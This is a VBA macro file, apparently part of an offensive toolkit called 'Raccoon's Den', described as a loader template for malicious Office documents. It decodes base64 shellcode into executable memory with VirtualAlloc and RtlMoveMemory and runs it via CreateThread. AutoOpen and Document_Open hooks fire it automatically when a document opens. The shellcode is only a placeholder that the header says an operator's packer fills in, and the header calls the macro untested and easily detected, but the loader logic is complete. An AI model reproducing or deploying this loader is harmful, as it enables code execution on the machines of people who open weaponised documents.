' macro.vba — Mode-3 loader template (Raccoon's Den, REST-GAP SCAFFOLD).
'
' HONEST STATUS: this loads the flat stub.bin from stub-src/shellcode/, which
' cannot be built on the dev host and whose fetch/crypto/exec stages are TODO.
' This macro is therefore an UNTESTED reference scaffold. The working staged-
' delivery path is Mode 2 (cmd/stub, pure Go). See stub-src/templates/README.md.
'
' __RD_SHELLCODE_B64__ is replaced by an operator-side packer with the base64 of
' a patched stub.bin. Textbook VirtualAlloc + CreateThread — heavily signatured
' by AMSI/EDR (see detection/sigma/). Provided for blueprint completeness only.

#If Win64 Then
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal Destination As LongPtr, ByRef Source As Any, ByVal Length As LongPtr) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As LongPtr, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, ByRef lpThreadId As Long) As LongPtr
#End If

Private Const MEM_COMMIT As Long = &H1000
Private Const PAGE_EXECUTE_READWRITE As Long = &H40

Private Function DecodeBase64(ByVal s As String) As Byte()
    Dim x As Object
    Set x = CreateObject("MSXML2.DOMDocument.3.0").createElement("b64")
    x.DataType = "bin.base64"
    x.Text = s
    DecodeBase64 = x.nodeTypedValue
End Function

Sub Run()
    ' REST-GAP: __RD_SHELLCODE_B64__ is a placeholder. Without a real patched
    ' stub.bin this decodes to nothing and does nothing.
    Dim b64 As String
    b64 = "__RD_SHELLCODE_B64__"
    If b64 = "__RD_SHELLCODE_B64__" Then Exit Sub  ' unpacked template: no-op

    Dim sc() As Byte
    sc = DecodeBase64(b64)

    Dim addr As LongPtr, tid As Long
    addr = VirtualAlloc(0, UBound(sc) + 1, MEM_COMMIT, PAGE_EXECUTE_READWRITE)
    RtlMoveMemory addr, sc(0), UBound(sc) + 1
    CreateThread 0, 0, addr, 0, 0, tid
End Sub

Sub AutoOpen()
    Run
End Sub
Sub Document_Open()
    Run
End Sub
